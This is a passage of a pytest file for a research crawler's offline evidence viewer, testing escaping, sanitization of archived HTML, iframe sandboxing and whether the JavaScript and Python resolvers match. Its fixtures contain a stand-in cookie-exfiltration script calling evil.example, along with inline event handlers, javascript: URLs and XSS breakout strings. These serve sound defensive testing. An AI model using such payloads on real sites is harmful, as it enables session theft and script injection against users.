"""Tests for the evidence viewer.

Offline, no browser, no JavaScript runtime. That shapes what can be asserted
and therefore what these tests are *for*.

What a Python test can establish about a generated viewer falls into three
kinds, in descending order of how much it is worth:

1. **Python-side behaviour** -- what `collect`, `sanitize_archived_html` and
   `render` produce. Tested directly.
2. **Contracts between the two languages** -- the fold table, the whitespace
   class, `MIN_QUOTE`, and the site-chrome skip-list all exist on both sides.
   These are *generated* from the Python side, so the test extracts them back
   out of the generated file and compares them to their source. That catches a
   generator bug today and a hand-written table tomorrow.
3. **Structure of the JavaScript** -- that the resolver still has three
   fallback stages, in the documented order, and still never folds case.
   Structural, not behavioural: it cannot prove the stages work, only that
   they are all still there.

What is NOT established here, and has to be said out loud rather than left to
be assumed: nothing below runs the resolver. A browser's `TreeWalker`,
`getComputedStyle`, `CSS.highlights` and the origin a sandboxed `srcdoc` frame
inherits are all unexercised by this file.
"""

from __future__ import annotations

import ast
import inspect
import json
import re
import textwrap
from pathlib import Path
from typing import Any, Final

import pytest

from crawler import archive, viewer
from crawler.anchor import _FOLD, MIN_QUOTE, build_anchor, normalize, resolve
from crawler.archive import html_to_text
from crawler.viewer import (
    CHROME_ROLES,
    CHROME_TAGS,
    EVIDENCE_STATES,
    VIEWER_NAME,
    build,
    collect,
    main,
    render,
    sanitize_archived_html,
)

# --------------------------------------------------------------------------
# Builders
# --------------------------------------------------------------------------

# Shaped after a real Bank of England page: the title appears in a breadcrumb,
# a complementary aside, a footer AND the `h1`, and there is non-chrome content
# (a cookie prompt, a skip link) ahead of the heading, so the anchor's prefix
# is non-empty. That combination is what makes the chrome skip-lists
# load-bearing rather than cosmetic -- see the test at the bottom of this file.
PAGE_ONE: Final[str] = """<!DOCTYPE html>
<html lang="en"><head><title>Bank Rate held</title>
<style>body{font-family:serif}</style></head>
<body>
  <div class="cookie-prompt"><p>We use cookies. Accept all or accept
     essential cookies only</p></div>
  <a class="skip" href="#main">Skip to main content</a>
  <nav aria-label="Breadcrumb"><ol>
    <li><a href="/">Home</a></li><li>Bank Rate held at 4%</li>
  </ol></nav>
  <header><div class="brand">Bank of England</div></header>
  <div class="banner"><h1>Bank Rate held at 4%</h1></div>
  <main id="main">
    <p>The Committee voted by a majority of seven to two to maintain Bank
       Rate at 4%.</p>
    <p>Inflation is expected to fall back towards the target over the
       coming year.</p>
  </main>
  <aside role="complementary"><p>Bank Rate held at 4%</p></aside>
  <footer><p>Bank Rate held at 4%</p></footer>
</body></html>
"""

# Genuinely ambiguous: the passage repeats with more than MAX_CONTEXT
# characters of identical text on both sides, so no amount of context
# separates the occurrences and `build_anchor` reports `unique=False`.
_FILLER_BEFORE: Final[str] = (
    "Section heading. "
    + "Introductory filler sentence that pads the context window. " * 4
)
_FILLER_AFTER: Final[str] = (
    " Trailing filler sentence that pads the other side of the window. " * 4
)
_REPEATED: Final[str] = (
    "Firms must treat customers fairly at every stage of the product lifecycle."
)
PAGE_TWO: Final[str] = (
    "<!DOCTYPE html><html><head><title>Repeated passage</title></head><body>"
    + "".join(
        f"<section><p>{_FILLER_BEFORE}</p><p>{_REPEATED}</p>"
        f"<p>{_FILLER_AFTER}</p></section>"
        for _ in range(3)
    )
    + "</body></html>"
)

HOSTILE_PAGE: Final[str] = """<!DOCTYPE html>
<html><head>
  <base href="https://evil.example/">
  <meta http-equiv="refresh" content="0;url=https://evil.example/live">
  <script>fetch("https://evil.example/exfil?c=" + document.cookie)</script>
</head>
<body onload="pwn()">
  <h1 onclick="pwn()">A headline that is long enough to anchor against</h1>
  <a href="javascript:pwn()">click</a>
  <img src="https://evil.example/pixel.png" onerror="pwn()">
  <p>Ordinary prose that a finding might quote from this archived page.</p>
  <script src="https://evil.example/late.js"></script>
</body></html>
"""

HOSTILE_TITLE: Final[str] = '</script><img onerror=alert(1)>'
HOSTILE_URL: Final[str] = 'https://example.org/a?q="><script>alert(2)</script>'
HOSTILE_QUESTION: Final[str] = '</title></head><body><img src=x onerror=alert(3)>'


def _anchor_for(html: str, quote: str) -> dict[str, Any]:
    a = build_anchor(html_to_text(html), quote)
    assert a is not None, f"fixture quote does not anchor: {quote!r}"
    return a.to_dict()


def make_run(
    tmp_path: Path,
    *,
    with_evidence: bool = True,
    question: str = "Did the Committee hold Bank Rate?",
    extra_findings: list[dict[str, Any]] | None = None,
    extra_pages: list[dict[str, Any]] | None = None,
    page_files: dict[str, str] | None = None,
) -> Path:
    """A run directory with the four evidence states represented."""
    run = tmp_path / "research-20261210T000000Z"
    (run / "evidence" / "pages").mkdir(parents=True)
    (run / "report.md").write_text("# report\n", encoding="utf-8")

    files = {"p1": PAGE_ONE, "p2": PAGE_TWO, "p3": HOSTILE_PAGE}
    files.update(page_files or {})
    for pid, body in files.items():
        (run / "evidence" / "pages" / f"{pid}.html").write_text(body, encoding="utf-8")

    pages = [
        {"id": "p1", "url": "https://www.bankofengland.co.uk/rate",
         "final_url": "https://www.bankofengland.co.uk/rate", "status": 200,
         "fetched_at": "2026-12-10T22:06:59+00:00", "content_type": "text/html",
         "path": "evidence/pages/p1.html", "bytes": len(PAGE_ONE)},
        {"id": "p2", "url": "https://www.fca.org.uk/duty",
         "final_url": "https://www.fca.org.uk/duty", "status": 200,
         "fetched_at": "2026-12-10T22:07:01+00:00", "content_type": "text/html",
         "path": "evidence/pages/p2.html", "bytes": len(PAGE_TWO)},
        {"id": "p3", "url": HOSTILE_URL,
         "final_url": HOSTILE_URL, "status": 404,
         "fetched_at": "2026-12-10T22:07:03+00:00", "content_type": "text/html",
         "path": "evidence/pages/p3.html", "bytes": len(HOSTILE_PAGE)},
    ] + list(extra_pages or [])

    findings = [
        # archived, anchored, unambiguous
        {"source_key": "boe", "url": "https://www.bankofengland.co.uk/rate",
         "title": "Bank Rate held at 4%", "published": "2026-12-01",
         "summary": "The Committee voted by a majority of seven to two to "
                    "maintain Bank Rate at 4%.",
         "page_id": "p1", "evidence": "archived", "endpoint": "",
         "anchors": {
             "title": _anchor_for(PAGE_ONE, "Bank Rate held at 4%"),
             "summary": _anchor_for(
                 PAGE_ONE,
                 "The Committee voted by a majority of seven to two to "
                 "maintain Bank Rate at 4%."),
         }},
        # archived, anchored, ambiguous: the passage appears twice identically
        {"source_key": "fca", "url": "https://www.fca.org.uk/duty",
         "title": "Consumer Duty", "published": "2026-11-20",
         "summary": "Firms must treat customers fairly at every stage of the "
                    "product lifecycle.",
         "page_id": "p2", "evidence": "archived", "endpoint": "",
         "anchors": {
             "summary": _anchor_for(
                 PAGE_TWO,
                 "Firms must treat customers fairly at every stage of the "
                 "product lifecycle."),
         }},
        # archived, but the quote was never located in the page
        {"source_key": "boe", "url": HOSTILE_URL,
         "title": HOSTILE_TITLE, "published": "2026-10-05",
         "summary": "A summary whose text is nowhere in the archived page.",
         "page_id": "p3", "evidence": "archived-no-anchor", "endpoint": "",
         "anchors": {}},
        # an API response: no HTML, and never will be
        {"source_key": "sec", "url": "https://www.sec.gov/ix?doc=/x.htm",
         "title": "Apple Inc 10-K", "published": "2026-09-30",
         "summary": "Annual report.", "page_id": "", "evidence": "api",
         "endpoint": "https://data.sec.gov/submissions/CIK0000320193.json",
         "anchors": {}},
        # nothing but the URL
        {"source_key": "ons", "url": "https://www.ons.gov.uk/x",
         "title": "UK trade", "published": "2026-11-12", "summary": "",
         "page_id": "", "evidence": "link-only", "endpoint": "", "anchors": {}},
    ] + list(extra_findings or [])

    manifest = {
        "question": question,
        "started_at": "2026-12-10T22:06:00Z",
        "finished_at": "2026-12-10T22:08:00Z",
        "sources": [
            {"source_key": "boe", "label": "Bank of England",
             "authority": "primary_gov", "authority_rank": 0},
            {"source_key": "fca", "label": "Financial Conduct Authority",
             "authority": "primary_gov", "authority_rank": 0},
            {"source_key": "sec", "label": "SEC EDGAR",
             "authority": "primary_filing", "authority_rank": 1},
            {"source_key": "ons", "label": "Office for National Statistics",
             "authority": "primary_gov", "authority_rank": 0},
        ],
        "findings": [
            {"source_key": f["source_key"], "url": f["url"], "title": f["title"],
             "published": f.get("published"),
             "authority": {"sec": "primary_filing"}.get(f["source_key"], "primary_gov"),
             "authority_rank": 1 if f["source_key"] == "sec" else 0}
            for f in findings
        ],
    }
    (run / "manifest.json").write_text(json.dumps(manifest, indent=2), encoding="utf-8")

    if with_evidence:
        index = {
            "created_at": "2026-12-10T22:08:00+00:00",
            "note": "HTML as served.",
            "summary": {"pages_archived": len(pages), "bytes": 1234,
                        "findings_indexed": len(findings), "findings_anchored": 2,
                        "skipped": {"page-too-large": 1}, "max_total_mb": 64.0,
                        "budget_reached": False},
            "pages": pages,
            "findings": findings,
        }
        (run / "evidence" / "index.json").write_text(
            json.dumps(index, indent=2), encoding="utf-8")
    return run


# -- extracting the generated parts back out --------------------------------


def data_block(html: str) -> dict[str, Any]:
    m = re.search(
        r'<script id="viewer-data" type="application/json">(.*?)</script>',
        html, re.S)
    assert m, "the viewer has no JSON data block"
    return json.loads(m.group(1))


def resolver_block(html: str) -> str:
    m = re.search(r'<script id="anchor-resolver">(.*?)</script>', html, re.S)
    assert m, "the viewer has no resolver block"
    return m.group(1)


def ui_block(html: str) -> str:
    m = re.search(r'<script id="viewer-ui">(.*?)</script>', html, re.S)
    assert m, "the viewer has no UI block"
    return m.group(1)


@pytest.fixture()
def viewer_html(tmp_path: Path) -> str:
    return build(make_run(tmp_path)).read_text(encoding="utf-8")


# --------------------------------------------------------------------------
# It runs and writes a file
# --------------------------------------------------------------------------


def test_build_writes_a_viewer(tmp_path: Path) -> None:
    run = make_run(tmp_path)
    out = build(run)
    assert out == run / VIEWER_NAME
    assert out.exists()
    html = out.read_text(encoding="utf-8")
    assert html.startswith("<!DOCTYPE html>")
    assert html.rstrip().endswith("</html>")


def test_build_honours_an_explicit_output_path(tmp_path: Path) -> None:
    run = make_run(tmp_path)
    out = build(run, out=tmp_path / "elsewhere" / "v.html")
    assert out.exists() and out.name == "v.html"
    assert not (run / VIEWER_NAME).exists()


def test_cli_prints_the_path(tmp_path: Path, capsys: pytest.CaptureFixture) -> None:
    run = make_run(tmp_path)
    assert main([str(run)]) == 0
    printed = capsys.readouterr().out.strip()
    assert printed == str(run / VIEWER_NAME)
    assert Path(printed).exists()


def test_cli_refuses_a_missing_run_directory(
    tmp_path: Path, capsys: pytest.CaptureFixture
) -> None:
    assert main([str(tmp_path / "nope")]) == 2
    assert "error" in capsys.readouterr().err


def test_open_flag_opens_the_file_url_and_default_does_not(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    run = make_run(tmp_path)
    opened: list[str] = []
    monkeypatch.setattr(viewer.webbrowser, "open", lambda u: opened.append(u))
    assert main([str(run)]) == 0
    assert opened == [], "the default must only print the path"
    assert main([str(run), "--open"]) == 0
    assert len(opened) == 1 and opened[0].startswith("file://")
    assert opened[0].endswith(VIEWER_NAME)


def test_a_run_with_no_findings_at_all_still_renders(tmp_path: Path) -> None:
    run = tmp_path / "empty"
    run.mkdir()
    (run / "manifest.json").write_text("{}", encoding="utf-8")
    html = build(run).read_text(encoding="utf-8")
    assert data_block(html)["rows"] == []


def test_an_unreadable_manifest_does_not_crash_the_generator(tmp_path: Path) -> None:
    run = tmp_path / "broken"
    run.mkdir()
    (run / "manifest.json").write_text("{ not json", encoding="utf-8")
    html = build(run).read_text(encoding="utf-8")
    assert data_block(html)["rows"] == []


# --------------------------------------------------------------------------
# Escaping: nothing from a run may become markup
# --------------------------------------------------------------------------


def test_a_hostile_title_is_escaped_and_never_raw(viewer_html: str) -> None:
    assert HOSTILE_TITLE not in viewer_html
    assert "<img onerror" not in viewer_html
    # Carried, escaped, in the only place run data is allowed to be.
    assert "\\u003c/script\\u003e\\u003cimg onerror=alert(1)\\u003e" in viewer_html
    titles = [r["title"] for r in data_block(viewer_html)["rows"]]
    assert HOSTILE_TITLE in titles, "the escape must be lossless, not lossy"


def test_a_url_containing_a_quote_and_a_script_tag_is_escaped(
    viewer_html: str
) -> None:
    assert HOSTILE_URL not in viewer_html
    assert '"><script>' not in viewer_html
    urls = [r["url"] for r in data_block(viewer_html)["rows"]]
    assert HOSTILE_URL in urls


def test_the_question_reaches_the_viewers_own_markup_escaped(
    tmp_path: Path
) -> None:
    """The question is one of the few strings written into the markup itself."""
    run = make_run(tmp_path, question=HOSTILE_QUESTION)
    html = build(run).read_text(encoding="utf-8")
    assert HOSTILE_QUESTION not in html
    assert "<img src=x" not in html
    assert "&lt;/title&gt;&lt;/head&gt;" in html
    # ...and the document still has exactly one title element.
    assert len(re.findall(r"<title>", html)) == 1


def test_the_data_block_cannot_be_closed_from_inside(viewer_html: str) -> None:
    """Every `<`, `>` and `&` in the payload is a unicode escape.

    This is the property the whole escaping story rests on: if a page title or
    an archived page could emit a literal `</script>`, it would break out of
    the JSON block and into the document.
    """
    m = re.search(
        r'<script id="viewer-data" type="application/json">(.*?)</script>',
        viewer_html, re.S)
    assert m
    payload = m.group(1)
    assert "<" not in payload and ">" not in payload and "&" not in payload
    assert json.loads(payload)   # ...and still parses


def test_only_three_script_elements_exist(viewer_html: str) -> None:
    """The viewer's own three. An archived page must contribute none."""
    assert viewer_html.lower().count("<script") == 3
    assert [m for m in re.findall(r'<script id="([^"]+)"', viewer_html)] == [
        "viewer-data", "anchor-resolver", "viewer-ui"]


def test_archived_content_never_reaches_the_viewers_own_dom(
    viewer_html: str
) -> None:
    """The UI builds nodes with textContent, so there is no innerHTML sink."""
    ui = ui_block(viewer_html)
    assert "innerHTML" not in ui
    assert "outerHTML" not in ui
    assert "insertAdjacentHTML" not in ui
    assert "document.write" not in ui


# --------------------------------------------------------------------------
# Sanitizing archived HTML
# --------------------------------------------------------------------------


def test_scripts_and_handlers_are_stripped_from_the_served_page(
    viewer_html: str
) -> None:
    page = data_block(viewer_html)["pages"]["p3"]
    assert page["embedded"] is True
    served = page["html"]
    assert "<script" not in served.lower()
    assert "exfil" not in served
    assert "late.js" not in served
    assert not re.search(r"\son[a-z]+\s*=", served, re.I), "an inline handler survived"
    assert "pwn()" not in served


@pytest.mark.parametrize(
    "hostile, gone",
    [
        ('<script>alert(1)</script>', "alert(1)"),
        ('<script src="//x/y.js"></script>', "y.js"),
        ('<SCRIPT TYPE="text/javascript">alert(1)</SCRIPT>', "alert(1)"),
        ('<div onclick="alert(1)">x</div>', "onclick"),
        ('<div ONMOUSEOVER=alert(1)>x</div>', "onmouseover"),
        ('<base href="https://evil/">', "<base"),
        ('<meta http-equiv="refresh" content="0;url=/x">', "refresh"),
    ],
)
def test_sanitize_removes_each_active_construct(hostile: str, gone: str) -> None:
    out = sanitize_archived_html(f"<!DOCTYPE html><html><head></head><body>{hostile}</body></html>")
    assert gone.lower() not in out.lower()


def test_sanitize_neutralises_javascript_urls() -> None:
    out = sanitize_archived_html('<body><a href="javascript:alert(1)">x</a></body>')
    assert "javascript:" not in out


def test_sanitize_survives_an_unclosed_script() -> None:
    """A truncated page is a normal thing to have archived."""
    out = sanitize_archived_html("<body><p>text</p><script>alert(1)")
    assert "alert(1)" not in out


def test_sanitize_does_not_eat_prose_that_merely_mentions_a_handler() -> None:
    """A page about HTML is a page a regulator might publish.

    Handler stripping that ran loose over the document would delete these
    words from the reading, and with them any anchor that quoted the sentence.
    """
    page = ("<body><p>Authors should avoid the onclick= attribute and the "
            "onerror=\"...\" pattern in published guidance.</p></body>")
    out = sanitize_archived_html(page)
    assert "avoid the onclick= attribute" in out
    assert 'onerror="..." pattern' in out


def test_sanitize_keeps_what_the_page_actually_said() -> None:
    """Styles and structure are evidence. Only what executes is removed."""
    out = sanitize_archived_html(PAGE_ONE)
    assert "font-family:serif" in out
    assert "The Committee voted by a majority" in out
    assert "<nav" in out and "<footer" in out


def test_sanitize_keeps_the_doctype_first(viewer_html: str) -> None:
    """A CSP meta prepended ahead of the doctype would force quirks mode."""
    served = data_block(viewer_html)["pages"]["p1"]["html"]
    assert served.lstrip().lower().startswith("<!doctype html>")
    assert "Content-Security-Policy" in served
    assert served.index("<!DOCTYPE") < served.index("Content-Security-Policy")


def test_the_csp_blocks_the_archived_page_from_phoning_home(
    viewer_html: str
) -> None:
    served = data_block(viewer_html)["pages"]["p1"]["html"]
    assert "default-src 'none'" in served
    # Inline styles stay allowed: the page's own <style> survived archiving.
    assert "style-src 'unsafe-inline'" in served


def test_links_in_an_archived_page_cannot_navigate_the_frame(
    viewer_html: str
) -> None:
    """Otherwise a click silently replaces the snapshot with today's page."""
    served = data_block(viewer_html)["pages"]["p1"]["html"]
    assert 'target="_blank"' in served
    assert "noopener" in served


# --------------------------------------------------------------------------
# The sandbox
# --------------------------------------------------------------------------


def test_the_iframe_is_sandboxed_without_allow_scripts(viewer_html: str) -> None:
    m = re.search(r"<iframe\b[^>]*>", viewer_html)
    assert m, "no iframe"
    tag = m.group(0)
    assert 'sandbox="allow-same-origin"' in tag
    for forbidden in ("allow-scripts", "allow-popups", "allow-forms",
                      "allow-top-navigation", "allow-modals", "allow-downloads",
                      "allow-pointer-lock", "allow-presentation"):
        assert forbidden not in tag, f"{forbidden} must not be granted"


def test_the_iframe_has_no_src_so_no_page_file_is_ever_loaded_by_url(
    viewer_html: str
) -> None:
    """Pages arrive as srcdoc. A file:// src would be a separate opaque
    origin and the resolver could not reach contentDocument at all."""
    tag = re.search(r"<iframe\b[^>]*>", viewer_html).group(0)
    assert " src=" not in tag
    assert "evidence/pages" not in tag
    assert "srcdoc" in ui_block(viewer_html)


# --------------------------------------------------------------------------
# The four evidence states, each distinctly
# --------------------------------------------------------------------------


def test_every_evidence_state_survives_into_the_payload(viewer_html: str) -> None:
    states = {r["evidence"] for r in data_block(viewer_html)["rows"]}
    assert states == set(EVIDENCE_STATES)


def test_each_state_has_its_own_copy_in_the_ui(viewer_html: str) -> None:
    """Four states, four distinct explanations -- not one empty panel."""
    ui = ui_block(viewer_html)
    assert 'row.evidence === "api"' in ui
    assert 'row.evidence === "link-only"' in ui
    assert 'row.evidence === "archived-no-anchor"' in ui
    for phrase in ("came from a JSON API", "kept only the URL",
                   "quote not located", "Could not locate this passage"):
        assert phrase in ui, f"missing the copy for {phrase!r}"


def test_an_api_finding_has_no_page_and_shows_its_endpoint(
    viewer_html: str
) -> None:
    d = data_block(viewer_html)
    row = next(r for r in d["rows"] if r["evidence"] == "api")
    assert row["page_id"] == ""
    assert row["endpoint"] == "https://data.sec.gov/submissions/CIK0000320193.json"
    assert row["url"] not in d["pages"]
    # No page record was created for it, so no frame can point at one.
    assert all(p["id"] != "" for p in d["pages"].values())
    assert "api" in [r["evidence"] for r in d["rows"]]
    assert "row.endpoint" in ui_block(viewer_html)


def test_an_api_finding_never_gets_an_archived_page_file(tmp_path: Path) -> None:
    """Even if a stray page record shares its URL, the entry's own
    `page_id` is what decides, and `archive.record` leaves it empty."""
    run = make_run(tmp_path)
    d = data_block(build(run).read_text(encoding="utf-8"))
    api_rows = [r for r in d["rows"] if r["evidence"] == "api"]
    assert api_rows
    for r in api_rows:
        assert r["page_id"] == ""


def test_a_link_only_finding_says_so(viewer_html: str) -> None:
    row = next(r for r in data_block(viewer_html)["rows"]
               if r["evidence"] == "link-only")
    assert row["page_id"] == ""
    assert row["anchors"] == {}


def test_archived_no_anchor_shows_the_page_but_holds_no_anchor(
    viewer_html: str
) -> None:
    d = data_block(viewer_html)
    row = next(r for r in d["rows"] if r["evidence"] == "archived-no-anchor")
    assert row["anchors"] == {}
    assert row["page_id"] == "p3"
    assert d["pages"]["p3"]["embedded"] is True, "the page is still shown"


def test_an_unknown_evidence_state_degrades_to_link_only(tmp_path: Path) -> None:
    """A newer archive naming a state this viewer does not know must not be
    silently rendered as though it were archived."""
    extra = [{"source_key": "boe", "url": "https://x/y", "title": "Future state",
              "published": None, "summary": "", "page_id": "p1",
              "evidence": "quantum-archived", "endpoint": "", "anchors": {}}]
    run = make_run(tmp_path, extra_findings=extra)
    d = data_block(build(run).read_text(encoding="utf-8"))
    row = next(r for r in d["rows"] if r["title"] == "Future state")
    assert row["evidence"] == "link-only"


# --------------------------------------------------------------------------
# Ambiguity
# --------------------------------------------------------------------------


def test_a_repeated_passage_is_marked_ambiguous(viewer_html: str) -> None:
    d = data_block(viewer_html)
    row = next(r for r in d["rows"] if r["title"] == "Consumer Duty")
    anchor = row["anchors"]["summary"]
    assert anchor["unique"] is False, "the fixture must actually be ambiguous"


def test_the_ui_labels_ambiguity_rather_than_resolving_it(
    viewer_html: str
) -> None:
    ui = ui_block(viewer_html)
    assert "unique === false" in ui
    assert "appears more than once" in ui
    assert "first occurrence is shown" in ui
    assert 'badge ambiguous' in ui


# --------------------------------------------------------------------------
# A run with no evidence directory
# --------------------------------------------------------------------------


def test_a_run_without_an_evidence_directory_still_produces_a_viewer(
    tmp_path: Path
) -> None:
    run = make_run(tmp_path, with_evidence=False)
    (run / "evidence").rename(run / "not-evidence")
    html = build(run).read_text(encoding="utf-8")
    d = data_block(html)
    assert d["rows"], "the findings list comes from the manifest alone"
    assert {r["evidence"] for r in d["rows"]} == {"link-only"}
    assert d["pages"] == {}
    assert any("predates the evidence archive" in n for n in d["notes"])
    assert d["run"]["has_evidence"] is False


def test_an_evidence_index_with_no_findings_falls_back_to_the_manifest(
    tmp_path: Path
) -> None:
    """Archiving ran and indexed nothing. The list must still match the
    report's, with every row honest about holding no page."""
    run = make_run(tmp_path)
    index = json.loads((run / "evidence" / "index.json").read_text())
    index["findings"] = []
    (run / "evidence" / "index.json").write_text(json.dumps(index), encoding="utf-8")
    d = data_block(build(run).read_text(encoding="utf-8"))
    assert len(d["rows"]) == 5
    assert {r["evidence"] for r in d["rows"]} == {"link-only"}
    assert any("holds no findings" in n for n in d["notes"])


def test_a_finding_absent_from_the_manifest_still_appears(tmp_path: Path) -> None:
    """The index is the list the viewer shows. A tier it cannot look up
    becomes "Other" rather than dropping the row."""
    extra = [{"source_key": "mystery", "url": "https://elsewhere/x",
              "title": "Unattributed finding", "published": None, "summary": "",
              "page_id": "", "evidence": "link-only", "endpoint": "",
              "anchors": {}}]
    run = make_run(tmp_path, extra_findings=extra)
    manifest = json.loads((run / "manifest.json").read_text())
    manifest["findings"] = [f for f in manifest["findings"]
                            if f["source_key"] != "mystery"]
    (run / "manifest.json").write_text(json.dumps(manifest), encoding="utf-8")
    d = data_block(build(run).read_text(encoding="utf-8"))
    row = next(r for r in d["rows"] if r["title"] == "Unattributed finding")
    assert row["tier"] == "Other"
    assert row["authority"] == "unknown"


def test_a_run_without_evidence_keeps_the_manifests_tiers(tmp_path: Path) -> None:
    run = make_run(tmp_path, with_evidence=False)
    (run / "evidence").rename(run / "not-evidence")
    d = data_block(build(run).read_text(encoding="utf-8"))
    tiers = {r["source_label"]: r["tier"] for r in d["rows"]}
    assert tiers["SEC EDGAR"] == "Company filings"
    assert tiers["Bank of England"] == "Government & regulators"


# --------------------------------------------------------------------------
# Missing and oversized pages
# --------------------------------------------------------------------------


def test_a_page_file_missing_from_disk_is_reported_not_faked(
    tmp_path: Path
) -> None:
    run = make_run(tmp_path)
    (run / "evidence" / "pages" / "p1.html").unlink()
    d = data_block(build(run).read_text(encoding="utf-8"))
    assert d["pages"]["p1"]["embedded"] is False
    assert d["pages"]["p1"]["reason"] == "missing"
    assert d["pages"]["p1"]["html"] == ""


def test_a_page_over_the_embed_budget_is_held_but_not_embedded(
    tmp_path: Path
) -> None:
    run = make_run(tmp_path)
    out = build(run, max_page_embed_mb=0.0001)
    d = data_block(out.read_text(encoding="utf-8"))
    assert all(p["embedded"] is False for p in d["pages"].values())
    assert {p["reason"] for p in d["pages"].values()} == {"page-too-large"}
    assert any("not embedded" in n for n in d["notes"])
    # The run still holds it, and the viewer says where.
    assert d["pages"]["p1"]["path"] == "evidence/pages/p1.html"


def test_the_total_embed_budget_stops_rather_than_fails(tmp_path: Path) -> None:
    run = make_run(tmp_path)
    d = data_block(build(run, max_embed_mb=0.0012).read_text(encoding="utf-8"))
    reasons = {p["reason"] for p in d["pages"].values()}
    assert "viewer-budget-reached" in reasons
    assert any(p["embedded"] for p in d["pages"].values()), "not all-or-nothing"


# --------------------------------------------------------------------------
# Honesty copy that must be present
# --------------------------------------------------------------------------


def test_the_snapshot_time_is_carried_for_every_page(viewer_html: str) -> None:
    for page in data_block(viewer_html)["pages"].values():
        assert page["fetched_at"], "a snapshot with no time is undatable evidence"
    assert "snapshot taken" in ui_block(viewer_html)


def test_the_live_url_is_offered_alongside_the_snapshot(viewer_html: str) -> None:
    assert "live page" in ui_block(viewer_html)


def test_the_unstyled_rendering_is_stated_once(viewer_html: str) -> None:
    assert viewer_html.count("render unstyled") == 1
    assert "no CSS, images or scripts" in viewer_html


def test_the_archives_own_skipped_pages_are_disclosed(viewer_html: str) -> None:
    notes = data_block(viewer_html)["notes"]
    assert any("page-too-large" in n for n in notes)


def test_a_non_200_archived_status_is_shown(viewer_html: str) -> None:
    assert data_block(viewer_html)["pages"]["p3"]["status"] == 404
    assert "archived status" in ui_block(viewer_html)


def test_keyboard_navigation_is_wired(viewer_html: str) -> None:
    ui = ui_block(viewer_html)
    assert '"j"' in ui and '"k"' in ui
    assert "ArrowDown" in ui and "ArrowUp" in ui


def test_findings_are_grouped_by_source_with_their_tier(viewer_html: str) -> None:
    groups = data_block(viewer_html)["groups"]
    assert len(groups) == 4
    assert all(g["label"] and g["tier"] for g in groups)
    # Primary government sources sort ahead of company filings.
    assert groups[-1]["label"] == "SEC EDGAR"
    assert groups[-1]["tier"] == "Company filings"


# --------------------------------------------------------------------------
# The resolver: the Python reference
# --------------------------------------------------------------------------

# (page text, quote, expected (start, end) in the NORMALIZED page text).
# Expected offsets are written out rather than computed, so a change in
# `anchor.resolve` shows up here as a diff and not as a silently-updated
# expectation.
RESOLVE_FIXTURES: Final[list[tuple[str, str, tuple[int, int]]]] = [
    (
        "The Bank of England said inflation would fall back to target.",
        "The Bank of England said inflation would fall back to target.",
        (0, 61),
    ),
    (
        "Intro sentence. The Committee voted seven to two. Closing sentence.",
        "The Committee voted seven to two.",
        (16, 49),
    ),
    (
        "Firms must treat customers fairly. Related: Firms must treat "
        "customers fairly. End.",
        "Firms must treat customers fairly.",
        (0, 34),
    ),
    (
        "A page with \u201ccurly quotes\u201d and an en\u2013dash in the prose.",
        "\u201ccurly quotes\u201d and an en\u2013dash",
        (12, 41),
    ),
    (
        "Leading noise.   The   passage    with   collapsible whitespace.",
        "The passage with collapsible whitespace.",
        (15, 55),
    ),
]


@pytest.mark.parametrize("page, quote, want", RESOLVE_FIXTURES)
def test_the_python_reference_resolves_to_the_expected_offsets(
    page: str, quote: str, want: tuple[int, int]
) -> None:
    anchor = build_anchor(page, quote)
    assert anchor is not None
    got = resolve(page, anchor)
    assert got == want
    assert normalize(page)[want[0]:want[1]] == anchor.exact


def test_stage_two_is_reached_when_the_context_changed() -> None:
    """An edit beside the quote must still resolve, on the quote alone."""
    page = "Before the quote. The Committee voted seven to two. After the quote."
    anchor = build_anchor(page, "The Committee voted seven to two.")
    assert anchor is not None
    edited = page.replace("Before the quote.", "An entirely different opening.")
    got = resolve(edited, anchor)
    assert got is not None
    assert normalize(edited)[got[0]:got[1]] == anchor.exact


def test_stage_three_is_reached_when_the_quote_itself_was_edited() -> None:
    page = "Opening. The Committee voted seven to two to hold Bank Rate. Close."
    anchor = build_anchor(page, "The Committee voted seven to two to hold Bank Rate.")
    assert anchor is not None
    edited = "Opening. The Committee voted seven to two to RAISE Bank Rate. Close."
    got = resolve(edited, anchor)
    assert got is not None
    located = normalize(edited)[got[0]:got[1]]
    assert anchor.exact.startswith(located), "stage 3 returns a leading slice"
    assert len(located) >= MIN_QUOTE


def test_a_quote_absent_from_the_page_resolves_to_nothing() -> None:
    """None is the answer the viewer turns into "could not locate"."""
    anchor = build_anchor(
        "The Committee voted seven to two to hold Bank Rate.",
        "The Committee voted seven to two to hold Bank Rate.")
    assert anchor is not None
    assert resolve("An unrelated page about agricultural subsidies.", anchor) is None


# --------------------------------------------------------------------------
# The resolver: the JavaScript must implement the same contract
# --------------------------------------------------------------------------


def test_the_js_fold_table_is_the_python_one(viewer_html: str) -> None:
    """Parsed back out and compared, not merely spot-checked.

    `viewer.py` generates this table from `anchor._FOLD`, so today it cannot
    disagree. The test is here for the day somebody edits the JavaScript by
    hand: a character added to `_FOLD` and not to the table fails right here.
    """
    js = resolver_block(viewer_html)
    m = re.search(r"const FOLD = (\{.*?\});", js, re.S)
    assert m, "no fold table in the resolver"
    table = json.loads(m.group(1))
    assert table == {chr(cp): rep for cp, rep in _FOLD.items()}


@pytest.mark.parametrize("codepoint", sorted(_FOLD))
def test_every_folded_character_appears_in_the_js(
    codepoint: int, viewer_html: str
) -> None:
    assert f"\\u{codepoint:04x}" in resolver_block(viewer_html)


def test_the_js_whitespace_class_matches_pythons(viewer_html: str) -> None:
    """Python's `\\s` and JavaScript's do not agree, so the class is derived.

    Python matches U+0085 and the C1 separators; JavaScript does not. Getting
    this wrong collapses whitespace one character differently from the anchors
    being resolved, and every anchor on the page stops resolving.
    """
    js = resolver_block(viewer_html)
    m = re.search(r"const WS = new RegExp\((\".*?\")\);", js)
    assert m, "no whitespace class in the resolver"
    emitted = json.loads(m.group(1))
    assert emitted == viewer.whitespace_class()

    # And it really is Python's set, re-derived here rather than restated.
    wanted = {cp for cp in range(0x3001) if re.fullmatch(r"\s", chr(cp))}
    pattern = re.compile(emitted.replace("\\u", "\\u"))
    matched = {cp for cp in range(0x3001) if pattern.fullmatch(chr(cp))}
    assert matched == wanted


def test_the_js_min_quote_is_the_python_one(viewer_html: str) -> None:
    js = resolver_block(viewer_html)
    m = re.search(r"const MIN_QUOTE = (\d+);", js)
    assert m and int(m.group(1)) == MIN_QUOTE


def test_the_js_resolver_has_all_three_stages_in_order(viewer_html: str) -> None:
    """The order is the contract: context, then quote, then leading slice.

